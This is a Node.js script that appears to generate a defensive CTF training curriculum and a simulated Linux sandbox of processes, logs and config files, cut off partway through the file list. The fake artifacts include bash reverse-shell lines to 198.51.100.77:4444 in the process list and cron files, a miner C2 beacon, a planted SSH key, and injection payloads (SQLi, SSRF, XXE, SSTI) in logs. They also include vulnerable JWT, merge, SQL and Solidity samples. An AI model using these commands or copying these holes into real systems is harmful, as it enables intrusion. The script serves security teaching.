#!/usr/bin/env node
/**
 * Generates & mathematically verifies all 250 Original, Un-Googleable Hands-On
 * Cybersecurity Professional CTF Missions + Full Interactive Virtual Lab Sandbox
 * (`assets/data/ctf-curriculum-100.js`).
 *
 * Categories (9 Official CTF Disciplines):
 *  - Web | Crypto | Forensics | OSINT | Reversing | Pwn (Binary Defense) | Stego | Misc | Mobile & Hardware
 *
 * Tiers & Career Ladder (250 Total | 67,500 XP):
 *  - EASY   (65 missions) — +100 XP each (Rank 0 unlocked)
 *  - NORMAL (75 missions) — +200 XP each (Rank 2 unlocked)
 *  - HARD   (60 missions) — +350 XP each (Rank 4 unlocked)
 *  - ELITE  (50 missions) — +500 XP each (Rank 6 unlocked)
 *
 * Completion Modes:
 *  - live-action : Solved directly by running the real Linux/Defense CLI command
 *                  (chmod, kill -9, rm, ufw deny, patch, vpn-connect, isolate, etc.)
 *                  WITHOUT needing "flag <answer>"!
 *  - lab-ctf     : Solved by investigating live sandbox artifacts (nmap, dirb, curl,
 *                  pcap, dig, exiftool, binwalk, objdump, checksec, apk-inspect,
 *                  firmware-inspect, grep, cat, strings, codec) to recover a unique
 *                  un-Googleable FS{...} flag!
 *
 * 100% Original & Ethical Defensive Training — Zero external platform plagiarism,
 * zero Googleable trivia, zero backend/admin disclosure.
 */

import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { fileURLToPath } from 'node:url';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const OUT_PATH = path.resolve(__dirname, '..', 'assets', 'data', 'ctf-curriculum-100.js');

/* ---------- Exact Mathematical Encoders (Matching TerminalDeck's Offline Codec Lab) ---------- */
const b64 = (s) => Buffer.from(s, 'utf8').toString('base64');
const hex = (s) => Buffer.from(s, 'utf8').toString('hex');
const rev = (s) => s.split('').reverse().join('');
const atbash = (s) => s.replace(/[a-zA-Z]/g, (c) => {
  const b = c <= 'Z' ? 65 : 97;
  return String.fromCharCode(b + (25 - (c.charCodeAt(0) - b)));
});
const caesar = (s, shift) => s.replace(/[a-zA-Z]/g, (c) => {
  const b = c <= 'Z' ? 65 : 97;
  return String.fromCharCode(((c.charCodeAt(0) - b + shift + 260) % 26) + b);
});
const rot47 = (s) => Array.from(s).map((ch) => {
  const code = ch.charCodeAt(0);
  return (code >= 33 && code <= 126) ? String.fromCharCode(33 + ((code - 33 + 47) % 94)) : ch;
}).join('');
const b32 = (s) => {
  const alpha = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
  const bytes = Buffer.from(s, 'utf8');
  let bits = 0; let val = 0; let out = '';
  for (const byte of bytes) {
    val = (val << 8) | byte;
    bits += 8;
    while (bits >= 5) { out += alpha[(val >>> (bits - 5)) & 31]; bits -= 5; }
  }
  if (bits > 0) out += alpha[(val << (5 - bits)) & 31];
  while (out.length % 8 !== 0) out += '=';
  return out;
};
const vigenereEnc = (s, key) => {
  const k = key.toUpperCase().replace(/[^A-Z]/g, '');
  let ki = 0;
  return s.replace(/[a-zA-Z]/g, (c) => {
    const base = c <= 'Z' ? 65 : 97;
    const shift = k.charCodeAt(ki++ % k.length) - 65;
    return String.fromCharCode(((c.charCodeAt(0) - base + shift) % 26) + base);
  });
};
const MORSE_MAP = { A:'.-',B:'-...',C:'-.-.',D:'-..',E:'.',F:'..-.',G:'--.',H:'....',I:'..',J:'.---',K:'-.-',L:'.-..',M:'--',N:'-.',O:'---',P:'.--.',Q:'--.-',R:'.-.',S:'...',T:'-',U:'..-',V:'...-',W:'.--',X:'-..-',Y:'-.--',Z:'--..','0':'-----','1':'.----','2':'..---','3':'...--','4':'....-','5':'.....','6':'-....','7':'--...','8':'---..','9':'----.' };
const toMorse = (s) => s.toUpperCase().split('').map((ch) => ch === ' ' ? '/' : (MORSE_MAP[ch] || '')).filter(Boolean).join(' ');
const xorHex = (s, key) => Array.from(Buffer.from(s, 'utf8')).map((byte) => (byte ^ key).toString(16).padStart(2, '0')).join(' ');
const xorKeyHex = (s, keyStr) => {
  const kb = Buffer.from(keyStr, 'utf8');
  return Array.from(Buffer.from(s, 'utf8')).map((byte, i) => (byte ^ kb[i % kb.length]).toString(16).padStart(2, '0')).join(' ');
};
const toBin = (s) => Array.from(Buffer.from(s, 'utf8')).map((byte) => byte.toString(2).padStart(8, '0')).join(' ');
const b64url = (obj) => Buffer.from(JSON.stringify(obj), 'utf8').toString('base64url');
const urlEnc = (s) => Array.from(s).map((ch) => '%' + ch.charCodeAt(0).toString(16).toUpperCase().padStart(2, '0')).join('');

/* ==================== INTERACTIVE VIRTUAL LINUX, NETWORK, FORENSICS, OSINT, REVERSING, BINARY, STEGO & MOBILE/HW SANDBOX ==================== */
const VLAB_SANDBOX = {
  version: '2.0.0',
  hostname: 'workstation-01',
  defaultCwd: '/home/analyst',
  categories: [
    { id: 'Web', label: 'Web', desc: 'Inspect HTTP headers, cookies, APIs, auth flows & patch web misconfigurations via curl, dirb & patch.' },
    { id: 'Crypto', label: 'Crypto', desc: 'Analyze encodings, classical/modern ciphers, XOR streams, JWTs, HMACs & hashes offline via codec lab.' },
    { id: 'Forensics', label: 'Forensics', desc: 'Investigate Linux logs, PCAP captures, memory/process anomalies, cron jobs & file headers.' },
    { id: 'OSINT', label: 'OSINT', desc: 'Correlate authorized lab DNS zones, TLS certificates, WHOIS/ASN records & public commit metadata.' },
    { id: 'Reversing', label: 'Reversing', desc: 'Analyze disassembly, pseudocode & obfuscated scripts via objdump, decompile & strings.' },
    { id: 'Pwn', label: 'Pwn (Binary Defense)', desc: 'Audit binary mitigations (checksec: NX/PIE/Canary/RELRO), stack frame math & memory-safe hardening.' },
    { id: 'Stego', label: 'Stego', desc: 'Recover hidden data inside EXIF metadata, PNG trailers, LSB planes, zero-width Unicode & audio headers.' },
    { id: 'Misc', label: 'Misc', desc: 'Master CIDR subnetting, Linux permissions, process containment, firewall rules & VPN cyber-range ops.' },
    { id: 'Mobile & Hardware', label: 'Mobile & Hardware', desc: 'Audit Android manifests, iOS plists, router firmware dumps, UART/JTAG locks & BLE services.' }
  ],
  beginnerPath: [
    '1. Verify your personal operator node ("myip") and unlock TerminalDeck User Clearance inside TTY0.',
    '2. Filter the 250-Quest Explorer by EASY difficulty and start with Web, Forensics, OSINT, and Misc.',
    '3. Keep an investigation log right inside TTY0 using "notes add <observation>" and "notes".',
    '4. Always inspect the sandbox artifacts FIRST ("ls", "cat", "grep", "nmap", "dirb", "curl", "pcap", "dig") before requesting "hint".',
    '5. For [⚡ LIVE ACTION] missions, execute the real defensive/operational command (chmod, kill -9, rm, ufw deny, patch, vpn-connect) directly — NO "flag" command required!',
    '6. Set up your Cyber-Range Lab VPN ("vpn-guide" -> "vpn-gen" -> "vpn-connect wg0") to unlock all 12 isolated 10.10.x.x Virtual Lab VMs.',
    '7. Level up from Easy into Medium/Normal, Hard & Elite — advancing into Crypto, Stego, Reversing, Pwn (Binary Defense) & Mobile/Hardware.',
    '8. ETHICAL RULE: Use security tools strictly inside authorized virtual labs or systems with explicit written permission.'
  ],
  procs: [
    { pid: 1, user: 'root', cpu: '0.1', mem: '0.3', cmd: '/sbin/init splash', rogue: false },
    { pid: 412, user: 'root', cpu: '0.2', mem: '0.5', cmd: '/usr/sbin/sshd -D -p 2294', rogue: false },
    { pid: 884, user: 'www-data', cpu: '0.8', mem: '1.4', cmd: 'nginx: worker process (/etc/nginx/nginx.conf)', rogue: false },
    { pid: 1120, user: 'postgres', cpu: '0.6', mem: '2.1', cmd: '/usr/lib/postgresql/17/bin/postgres -h 0.0.0.0', rogue: false },
    { pid: 4821, user: 'www-data', cpu: '89.4', mem: '11.2', cmd: '/tmp/.xmr_beacon --c2 185.220.101.45:4444 --tag FS{BEACON_PID_4821}', rogue: true },
    { pid: 5190, user: 'shadow', cpu: '4.7', mem: '0.9', cmd: '/bin/bash -i >& /dev/tcp/198.51.100.77/4444 0>&1 # FS{REVSHELL_PID_5190}', rogue: true },
    { pid: 6044, user: 'node', cpu: '1.5', mem: '3.4', cmd: 'node /opt/app/worker.js --debug --inspect=0.0.0.0:9229', rogue: true },
    { pid: 7312, user: 'redis', cpu: '0.4', mem: '1.1', cmd: 'redis-server 0.0.0.0:6379 --protected-mode no', rogue: false }
  ],
  sockets: [
    { proto: 'tcp', local: '0.0.0.0:2294', state: 'LISTEN', pid: 412, proc: 'sshd', note: 'Stealth SSH Port (FS{SOCKET_SSH_2294})' },
    { proto: 'tcp', local: '0.0.0.0:80', state: 'LISTEN', pid: 884, proc: 'nginx', note: 'Web frontend (HTTP)' },
    { proto: 'tcp', local: '0.0.0.0:443', state: 'LISTEN', pid: 884, proc: 'nginx', note: 'TLS 1.3 gateway' },
    { proto: 'tcp', local: '10.10.24.14:49102->185.220.101.45:4444', state: 'ESTAB', pid: 4821, proc: '.xmr_beacon', note: 'ACTIVE ROGUE C2 EGRESS!' },
    { proto: 'tcp', local: '10.10.24.14:51204->198.51.100.77:4444', state: 'ESTAB', pid: 5190, proc: 'bash', note: 'ACTIVE CRON REVERSE SHELL!' },
    { proto: 'tcp', local: '0.0.0.0:5432', state: 'LISTEN', pid: 1120, proc: 'postgres', note: 'EXPOSED DB — should bind 127.0.0.1!' },
    { proto: 'tcp', local: '0.0.0.0:6379', state: 'LISTEN', pid: 7312, proc: 'redis-server', note: 'UNAUTH REDIS — should bind 127.0.0.1 + requirepass!' },
    { proto: 'tcp', local: '0.0.0.0:9229', state: 'LISTEN', pid: 6044, proc: 'node', note: 'EXPOSED NODE DEBUG INSPECTOR!' },
    { proto: 'udp', local: '0.0.0.0:51820', state: 'UNCONN', pid: 1, proc: 'wireguard', note: 'Cyber-Range Lab VPN UDP/51820' }
  ],
  files: {
    '/home/analyst/.ssh/id_ed25519': {
      mode: '0644', owner: 'analyst',
      lines: [
        '# [FS-LAB SYNTHETIC ED25519 KEY PLACEHOLDER — ZERO REAL KEY MATERIAL]',
        '# WARNING: Permissions are currently 0644 (world-readable) — OpenSSH refuses this key!',
        '# Fix live with: chmod 600 ~/.ssh/id_ed25519',
        'LAB_KEY_ID=fs-ed25519-sandbox-2027'
      ]
    },
    '/home/analyst/.ssh/authorized_keys': {
      mode: '0600', owner: 'analyst',
      lines: [
        'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFsAnalystValidKey2027 analyst@workstation-01',
        'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIRogueInjectedKey9912 backdoor@198.51.100.77 # FS{ROGUE_SSH_KEY_77}'
      ]
    },
    '/home/analyst/deploy.sh': {
      mode: '0777', owner: 'analyst',
      lines: [
        '#!/usr/bin/env bash',
        '# WARNING: Mode is 0777 (world-writable script!) — Lock down to rwxr-xr-x live via chmod 755 ~/deploy.sh',
        'set -euo pipefail',
        'echo "Deploying CyberDeckOS static bundle..."'
      ]
    },
    '/home/analyst/.env': {
      mode: '0644', owner: 'analyst',
      lines: [
        '# WARNING: Secrets file is mode 0644 (readable by other local users)!',
        '# Lock down strictly to owner read-only (r--------) live via: chmod 400 ~/.env',
        'APP_ENV=production',
        'VAULT_SEAL_TOKEN=FS{ENV_LOCKED_400}'
      ]
    },
    '/var/log/auth.log': {
      mode: '0640', owner: 'root',
      lines: [
        'Jan 02 03:09:11 workstation-01 sshd[412]: Server listening on 0.0.0.0 port 2294.',
        'Jan 02 03:11:02 workstation-01 sshd[412]: Failed password for invalid user admin from 185.220.101.45 port 54120 ssh2',
        'Jan 02 03:11:04 workstation-01 sshd[412]: Failed password for root from 185.220.101.45 port 54124 ssh2',
        'Jan 02 03:11:06 workstation-01 sshd[412]: Failed password for root from 185.220.101.45 port 54130 ssh2 (burst=142/min)',
        'Jan 02 03:14:28 workstation-01 sshd[412]: Accepted publickey for analyst from 10.10.24.14 port 44102 ssh2: ED25519 SHA256:FS_AUTH_OK_2294',
        'Jan 02 03:19:44 workstation-01 sudo: www-data : command not allowed ; TTY=unknown ; COMMAND=/bin/cat /etc/shadow # INCIDENT_TAG=FS{AUTH_BRUTE_185}'
      ]
    },
    '/var/log/nginx/access.log': {
      mode: '0644', owner: 'www-data',
      lines: [
        '203.0.113.55 - - [02/Jan/2027:04:01:12 +0000] "GET /%65%74%63%2F%73%68%61%64%6F%77 HTTP/2" 403 192 "-" "curl/8.7"',
        '203.0.113.88 - - [02/Jan/2027:04:03:45 +0000] "GET /search?q=1%27+AND+SLEEP(5)--+- HTTP/2" 200 1024 "-" "sqlprobe/1.2" rt=5.018s tag=FS{BLIND_SQLI_5018}',
        '198.51.100.31 - - [02/Jan/2027:04:06:19 +0000] "GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/ HTTP/2" 200 842 "-" "python-httpx" tag=FS{SSRF_IMDS_31}',
        '198.51.100.31 - - [02/Jan/2027:04:07:02 +0000] "GET /api/invoices/1043 HTTP/2" 200 612 "caller_uid=1042" "Mozilla/5.0" tag=FS{IDOR_INV_1043}',
        '198.51.100.90 - - [02/Jan/2027:04:09:40 +0000] "POST /graphql HTTP/2" 200 18420 "-" "batch-500-aliases" tag=FS{GQL_BATCH_500}',
        '198.51.100.91 - - [02/Jan/2027:04:11:15 +0000] "GET /account/settings/avatar.css HTTP/2" 200 4120 "CF-Cache-Status: HIT" tag=FS{CACHE_DECEPT_CSS}'
      ]
    },
    '/var/log/audit/audit.log': {
      mode: '0600', owner: 'root',
      lines: [
        'type=SYSCALL msg=audit(1798862001.104:412): arch=c000003e syscall=59 success=yes exe="/usr/bin/bash" key="shell_from_web" uid=33(www-data) tag=FS{AUDIT_SYSCALL_59}',
        'type=EXECVE msg=audit(1798862001.104:412): argc=3 a0="bash" a1="-c" a2="/tmp/.xmr_beacon --c2 185.220.101.45:4444"',
        'type=PATH msg=audit(1798862044.220:419): item=0 name="/usr/local/bin/sys_diag" mode=0104755 ouid=0 ogid=0 note="UNEXPECTED_SUID_4755"',
        'type=SYSCALL msg=audit(1798862099.512:425): syscall=101(ptrace) comm="inject_probe" target_pid=412 note="BLOCK_WITH_PTRACE_SCOPE_2"'
      ]
    },
    '/var/log/waf.log': {
      mode: '0644', owner: 'root',
      lines: [
        '2027-01-02T04:11:09Z [WAF] RULE=941100 payload="&#70;&#83;&#123;&#88;&#83;&#83;&#95;&#79;&#75;&#125;" action=BLOCKED',
        '2027-01-02T04:12:14Z [WAF] RULE=932160 src=192.168.40.64/26 msg="Rogue scanner burst from /26 subnet"',
        '2027-01-02T04:13:02Z [WAF] RULE=921110 payload="<!DOCTYPE x [<!ENTITY xxe SYSTEM \'file:///etc/passwd\'>]>" tag=FS{XXE_DTD_BLOCKED}',
        '2027-01-02T04:14:55Z [WAF] RULE=942490 payload="{\"user\":\"admin\",\"pass\":{\"$ne\":\"\"}}" tag=FS{NOSQL_OP_942}',
        '2027-01-02T04:16:22Z [WAF] RULE=949110 payload="{{7*7}}" target="/render" tag=FS{SSTI_JINJA_49}',
        '2027-01-02T04:18:10Z [WAF] RULE=920230 payload="aaaaaaaaaaaaaaaaaaaaaaaaa!" cpu_ms=9840 tag=FS{REDOS_BACKTRACK_9840}'
      ]
    },
    '/etc/ssh/sshd_config': {
      mode: '0600', owner: 'root',
      lines: [
        '# CyberDeckOS Lab OpenSSH Configuration',
        'Port 2294',
        'PermitRootLogin yes          # INSECURE — patch ssh PermitRootLogin=no',
        'PasswordAuthentication yes   # INSECURE — switch to key-only Ed25519',
        'AllowUsers analyst',
        '# AUDIT_TOKEN=FS{SSHD_PORT_2294}'
      ]
    },
    '/etc/nginx/nginx.conf': {
      mode: '0644', owner: 'root',
      lines: [
        'server {',
        '  listen 80; listen 443 ssl;',
        '  server_name lab-vault-01.fs.local;',
        '  autoindex on;              # INSECURE — patch nginx autoindex=off',
        '  server_tokens on;          # INSECURE — leaks exact Nginx version',
        '  # MISSING: Strict-Transport-Security  (patch nginx hsts=on)',
        '  # MISSING: Content-Security-Policy    (patch nginx csp=strict)',
        '  # MISSING: X-Frame-Options / frame-ancestors (patch nginx xfo=deny)',
        '  # MISSING: location ~ /\\.git { deny all; }   (patch nginx deny-git)',
        '  # MISSING: limit_req_zone rate limit         (patch nginx rate-limit)',
        '  location /uploads/ { fastcgi_pass php:9000; } # INSECURE — patch nginx no-exec-uploads',
        '}'
      ]
    },
    '/etc/cron.d/sys_health_sync': {
      mode: '0644', owner: 'root',
      lines: [
        '# MALICIOUS PERSISTENCE JOB DISCOVERED BY DFIR AUDIT!',
        '# Eradicate live using: rm /etc/cron.d/sys_health_sync',
        '*/5 * * * * shadow /bin/bash -c "exec 5<>/dev/tcp/198.51.100.77/4444; echo RlN7Q1JPTl9QRVJTSVNUXzQ0NDR9 >&5"'
      ]
    },
    '/var/www/html/.shell.php': {
      mode: '0644', owner: 'www-data',
      lines: [
        '<?php /* DEFACED PORTAL BACKDOOR SAMPLE (INERT TEXT ONLY) */',
        '// Discovered during national portal integrity audit -> Eradicate live: rm /var/www/html/.shell.php',
        '// BACKDOOR_IOC_TAG=FS{WEBSHELL_ERADICATED_261}',
        '?>'
      ]
    },
    '/etc/ld.so.preload': {
      mode: '0644', owner: 'root',
      lines: [
        '/lib/x86_64-linux-gnu/.libhide.so   # USERLAND ROOTKIT PRELOAD! Eradicate live: rm /etc/ld.so.preload',
        '# ROOTKIT_AUDIT_TAG=FS{LD_PRELOAD_CLEAN_263}'
      ]
    },
    '/etc/sudoers.d/ops': {
      mode: '0440', owner: 'root',
      lines: [
        '# CRITICAL PRIVILEGE ESCALATION RISK — www-data granted passwordless sudo!',
        'www-data ALL=(ALL) NOPASSWD: /usr/bin/find   # Fix live: patch sudoers restrict',
        '# AUDIT_FLAG=FS{SUDOERS_NOPASS_264}'
      ]
    },
    '/var/log/nginx/ddos.log': {
      mode: '0644', owner: 'www-data',
      lines: [
        '2027-01-02T23:10:01Z [EDGE-WAF] src=198.51.100.200 reqs_per_sec=18400 uri=/login status=429 vector=L7_HTTP_FLOOD tag=FS{DDOS_L7_200}',
        '2027-01-02T23:10:02Z [KERNEL]   tcp_syn_backlog=99% syncookies=OFF -> Enable via: patch ddos syn-cookies',
        '2027-01-02T23:10:04Z [EDGE-WAF] Recommend: ufw deny from 198.51.100.200 && patch ddos rate-zone'
      ]
    },
    '/opt/app/sbom.json': {
      mode: '0644', owner: 'analyst',
      lines: [
        '{ "bomFormat": "CycloneDX", "specVersion": "1.6",',
        '  "components": [',
        '    { "name": "xml-parse-lite", "version": "1.2.0", "cve": "CVE-2026-44102", "cvss": 9.1, "fixedIn": "1.4.2", "flag": "FS{SBOM_CVE_44102}" },',
        '    { "name": "safe-crypto-ed", "version": "3.1.0", "cve": "NONE" }',
        '  ] }'
      ]
    },
    '/opt/cloud/cloudtrail.json': {
      mode: '0640', owner: 'root',
      lines: [
        '{ "eventTime": "2027-01-02T22:41:09Z", "userIdentity": "dev-ci-bot", "sourceIPAddress": "203.0.113.177",',
        '  "eventName": "iam:AttachUserPolicy", "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess",',
        '  "alert": "UNAUTHORIZED_IAM_ESCALATION", "auditFlag": "FS{CLOUDTRAIL_IAM_177}" }'
      ]
    },
    '/var/log/canary.log': {
      mode: '0640', owner: 'root',
      lines: [
        '2027-01-02T23:22:14Z [CANARY-ALERT] Decoy file "/srv/finance/Q4_payroll_decoy.xlsx" opened by src=10.10.25.91 user=svc_temp!',
        '2027-01-02T23:22:15Z [CANARY-TAG]   ZERO_FALSE_POSITIVE_TRIPWIRE -> FS{CANARY_TRIPWIRE_91}'
      ]
    },
    '/var/log/ransomware_edr.log': {
      mode: '0600', owner: 'root',
      lines: [
        '2027-01-02T23:30:02Z [EDR-CRITICAL] host=pos-store-01 cmd="lvremove -f /dev/vg0/snap_backup" tactic=T1490(InhibitSystemRecovery)',
        '2027-01-02T23:30:04Z [EDR-CRITICAL] Mass file rename burst: 420 files -> *.locked27 in 1.8s! Ransom_Tag=FS{RANSOM_T1490_STOP}',
        '2027-01-02T23:30:05Z [DEFENSE-PLAYBOOK] Immediately run: isolate pos-store-01 && patch backup verify-offline'
      ]
    },
    '/etc/redis/redis.conf': {
      mode: '0640', owner: 'redis',
      lines: [
        'bind 0.0.0.0                 # INSECURE — patch redis bind=127.0.0.1',
        'port 6379',
        'protected-mode no',
        '# requirepass <unset>        # INSECURE — patch redis requirepass=on',
        '# AUDIT_TAG=FS{REDIS_BIND_LOOPBACK}'
      ]
    },
    '/etc/postgresql/pg_hba.conf': {
      mode: '0640', owner: 'postgres',
      lines: [
        '# TYPE  DATABASE  USER  ADDRESS     METHOD',
        'host    all       all   0.0.0.0/0   md5   # INSECURE — patch postgres scram-sha-256 & patch postgres bind=127.0.0.1',
        '# AUDIT_TAG=FS{PG_SCRAM_256}'
      ]
    },
    '/etc/sysctl.conf': {
      mode: '0644', owner: 'root',
      lines: [
        'kernel.yama.ptrace_scope = 0   # INSECURE — patch sysctl ptrace_scope=2',
        'kernel.kptr_restrict = 0       # INSECURE — patch sysctl kptr_restrict=2',
        'net.ipv4.tcp_syncookies = 0    # INSECURE — enable SYN flood defense'
      ]
    },
    '/etc/wireguard/wg0.conf': {
      mode: '0600', owner: 'root',
      lines: [
        '[Interface]',
        'PrivateKey = <LOCAL_CURVE25519_SEALED>',
        'Address = 10.10.24.14/32',
        'DNS = 10.10.24.1',
        '',
        '[Peer]',
        'PublicKey = FS_LAB_GW_PUBKEY_2027_VERIFIED==',
        'Endpoint = lab-gw.fs.local:51820',
        'AllowedIPs = 10.10.0.0/16',
        'PersistentKeepalive = 25',
        '# AUDIT_FLAG=FS{WG_SPLIT_51820}'
      ]
    },
    '/etc/firewall/nftables.rules': {
      mode: '0640', owner: 'root',
      lines: [
        '# Top-Down First-Match Audit Snapshot',
        'RULE 01: ALLOW TCP DST 2294 SRC 0.0.0.0/0      # SHADOWS RULE 02!',
        'RULE 02: DENY  TCP DST 2294 SRC 203.0.113.0/24 # Unreachable due to Rule 01!',
        'EGRESS_POLICY: ALLOW_ALL                       # Missing VPN kill-switch — patch firewall reorder / patch vpn killswitch',
        '# AUDIT_FLAG=FS{FW_SHADOW_RULE01}'
      ]
    },
    '/tmp/.xmr_beacon': {
      mode: '0755', owner: 'www-data',
      lines: [
        'HEX_MAGIC: 7F 45 4C 46 02 01 01 00 00 00 00 00 00 00 00 00',
        'ELF64 LSB executable, x86-64, stripped',
        'STRINGS: .rodata -> c2_host="185.220.101.45:4444"',
        `STRINGS: .rodata -> xor_key=0x55 payload_hex="${xorHex('FS{ELF_BEACON_0X55}', 0x55)}"`,
        'STRINGS: .rodata -> kill_cmd="kill -9 4821"'
      ]
    },
    '/var/www/uploads/invoice.jpg': {
      mode: '0644', owner: 'www-data',
      lines: [
        'HEX_MAGIC: 4D 5A 90 00 03 00 00 00 04 00 00 00 FF FF 00 00',
        'WARNING: Extension claims .jpg (FFD8FFE0) but header is Windows PE/MZ executable (4D 5A)!',
        'EMBEDDED_TAG: FS{MAGIC_POLYGLOT_MZ}'
      ]
    },
    '/var/www/uploads/report.docx': {
      mode: '0644', owner: 'www-data',
      lines: [
        'HEX_MAGIC: 50 4B 03 04 14 00 00 00 08 00',
        'Archive Member 01: [Content_Types].xml',
        'Archive Member 02: ../../../../etc/cron.d/zipslip_dropper  <-- ZIP SLIP TRAVERSAL DETECTED!',
        'EMBEDDED_TAG: FS{PKZIP_SLIP_504B}'
      ]
    },
    '/opt/app/jwt_verify.js': {
      mode: '0644', owner: 'analyst',
      lines: [
        '// VULNERABLE JWT VERIFIER AUDIT SAMPLE',
        'function verifyToken(tok, pubKey) {',
        '  const hdr = JSON.parse(atob(tok.split(".")[0]));',
        '  // BUG 1: Accepts hdr.alg === "none" and dynamic HS256 using RSA pubKey!',
        '  // BUG 2: Fetches arbitrary remote URL from hdr.jku without allowlist!',
        '  // BUG 3: Never validates payload.aud === "billing-api"!',
        '  return jwt.verify(tok, pubKey, { algorithms: [hdr.alg] });',
        '}',
        '// Fix live: patch jwt pin=RS256 | patch jwt check-aud | patch jwt ignore-jku'
      ]
    },
    '/opt/app/merge.js': {
      mode: '0644', owner: 'analyst',
      lines: [
        '// VULNERABLE RECURSIVE MERGE AUDIT SAMPLE (Node.js)',
        'function deepMerge(target, src) {',
        '  for (const k of Object.keys(src)) {',
        '    // BUG: Does not block "__proto__", "constructor", or "prototype"!',
        '    if (typeof src[k] === "object") deepMerge(target[k] ||= {}, src[k]);',
        '    else target[k] = src[k];',
        '  }',
        '}',
        '// Fix live: patch proto object-create-null  |  TAG: FS{PROTO_GUARD_NULL}'
      ]
    },
    '/opt/app/sql_report.py': {
      mode: '0644', owner: 'analyst',
      lines: [
        '# SECOND-ORDER SQLi AUDIT SAMPLE',
        'def nightly_report(db, stored_user):',
        '    # BUG: Concatenates DB-stored username directly into SQL!',
        '    q = f"SELECT total FROM invoices WHERE owner = \'{stored_user}\'"',
        '    return db.execute(q)',
        '# Fix live: patch sql parameterized  |  TAG: FS{SQL_PARAM_SAFE}'
      ]
    },
    '/opt/app/stripe_hook.js': {
      mode: '0644', owner: 'analyst',
      lines: [
        '// UNVALIDATED WEBHOOK & RACE CONDITION AUDIT SAMPLE',
        'app.post("/api/stripe-hook", (req, res) => {',
        '  // BUG 1: Missing HMAC-SHA256 verification on Stripe-Signature using timingSafeEqual!',
        '  // BUG 2: /redeem-giftcard lacks SELECT FOR UPDATE / atomic conditional UPDATE!',
        '  markOrderPaid(req.body.orderId);',
        '});',
        '// Fix live: patch webhook hmac-verify | patch race atomic-tx'
      ]
    },
    '/opt/app/Dockerfile': {
      mode: '0644', owner: 'analyst',
      lines: [
        'FROM node:22-alpine',
        '# BUG 1: Running as root + docker-compose mounts /var/run/docker.sock!',
        '# BUG 2: No seccomp-bpf syscall profile attached!',
        'USER root',
        'COPY . /app',
        'CMD ["node", "/app/worker.js"]'
      ]
    },
    '/opt/app/k8s-pod.yaml': {
      mode: '0644', owner: 'analyst',
      lines: [
        'apiVersion: v1',
        'kind: Pod',
        'metadata: { name: "lab-k8s-07-audit-pod" }',
        'spec:',
        '  containers:',
        '    - name: worker',
        '      securityContext: { privileged: true, readOnlyRootFilesystem: false }',
        '  volumes:',
        '    - name: node-root',
        '      hostPath: { path: "/" }',
        '# Fix live: patch k8s privileged=false | patch k8s drop-hostpath | patch k8s readonly-rootfs'
      ]
    },
    '/opt/app/github-ci.yml': {
      mode: '0644', owner: 'analyst',
      lines: [
        'name: Fork PR Preview',
        'on:',
        '  pull_request_target:   # CRITICAL BUG: Runs untrusted fork code with write GITHUB_TOKEN!',
        'jobs:',
        '  build:',
        '    steps:',
        '      - uses: actions/checkout@v4',
        '        with: { ref: "${{ github.event.pull_request.head.sha }}" }',
        '      - run: npm install',
        '# Fix live: patch ci pull_request  |  TAG: FS{CI_PR_SAFE_2027}'
      ]
    },
    '/opt/app/Vault.sol': {
      mode: '0644', owner: 'analyst',
      lines: [
        '// SPDX-License-Identifier: MIT',
        'contract TreasuryVault {',
        '  mapping(address => uint256) public balances;',
        '  function withdraw() external {',
        '    uint256 bal = balances[msg.sender];',
        '    // CRITICAL REENTRANCY BUG: External call happens BEFORE state update!',
        '    (bool ok,) = msg.sender.call{value: bal}("");',
        '    require(ok);',
        '    balances[msg.sender] = 0;',
        '  }',
        '}',
        '// Fix live: patch solidity cei-guard  |  TAG: FS{CEI_REENTRANCY_GUARD}'
      ]
    },
    '/opt/app/package.json': {
      mode: '0644', owner: 'analyst',
      lines: [
        '{ "name": "fs-portal", "version": "1.0.0",',
        '  "dependencies": {',
        '    "internal-auth-helper": "^99.0.0",  // <-- DEPENDENCY CONFUSION HIJACKED FROM PUBLIC NPM!',
        '    "express": "4.21.0"',
        '  },',
        '  "securityAudit": "TAG=FS{DEP_CONFUSION_99} — Fix live: patch supply-chain pin-lockfile"',
        '}'
      ]
    },
    /* --- Legacy 14 /lab/evidence/ artifacts preserved 100% --- */
    '/lab/evidence/briefing.txt': {
      mode: '0444', owner: 'ctf',
      lines: [
        '==================================================================',
        '  FS-OS // 250-CHALLENGE REAL-TIME HANDS-ON CTF ARENA (TTY0)',
        '==================================================================',
        '9 Categories: Web | Crypto | Forensics | OSINT | Reversing | Pwn | Stego | Misc | Mobile & Hardware',
        'Modes       : [⚡ LIVE ACTION] Run real Linux/Defense commands directly — NO "flag" needed!',
        '              [🎯 LAB CTF]     Chain nmap, dirb, curl, pcap, dig, exiftool, objdump, checksec, codec!',
        'Quick Start : "path" (Beginner Path) | "quests" | "boxes" | "vpn-guide" | "notes" | "tools"'
      ]
    },
    '/lab/evidence/signal_01.hex': {
      mode: '0444', owner: 'ctf',
      lines: [
        '# [CTF-025 INTERCEPTED TELEMETRY FRAME]',
        '# Encoding Layers: HEX -> BASE64 -> FLAG',
        `PAYLOAD_HEX = ${hex(b64('FS{SIGNAL_BREACH}'))}`,
        '# Tip: hex2txt <hex>  then  b64dec <output>'
      ]
    },
    '/lab/evidence/waf_alert.log': {
      mode: '0444', owner: 'ctf',
      lines: [
        '2027-01-02T04:11:09Z [IDS-EDGE] ALERT vector=SSRF target=http://169.254.169.254/latest/meta-data/',
        '2027-01-02T04:11:12Z [NET-SEG]  CONTAINED_SUBNET=192.168.40.64/26',
        '2027-01-02T04:11:15Z [TASK]     CTF-026 requires the exact broadcast IPv4 of CONTAINED_SUBNET.',
        '# Tip: Run "cidr 192.168.40.64/26" right inside this terminal.'
      ]
    },
    '/lab/evidence/crontab.bak': {
      mode: '0444', owner: 'ctf',
      lines: [
        '# [CTF-056 INCIDENT RESPONSE SNAPSHOT — SANDBOX]',
        '-rwsr-xr-x 1 root shadow 48120 Jan 02 03:10 /usr/local/bin/sys_diag',
        'MAGIC_HEADER = 7F 45 4C 46 02 01 01 00',
        '*/5 * * * * shadow bash -i >& /dev/tcp/198.51.100.77/4444 0>&1',
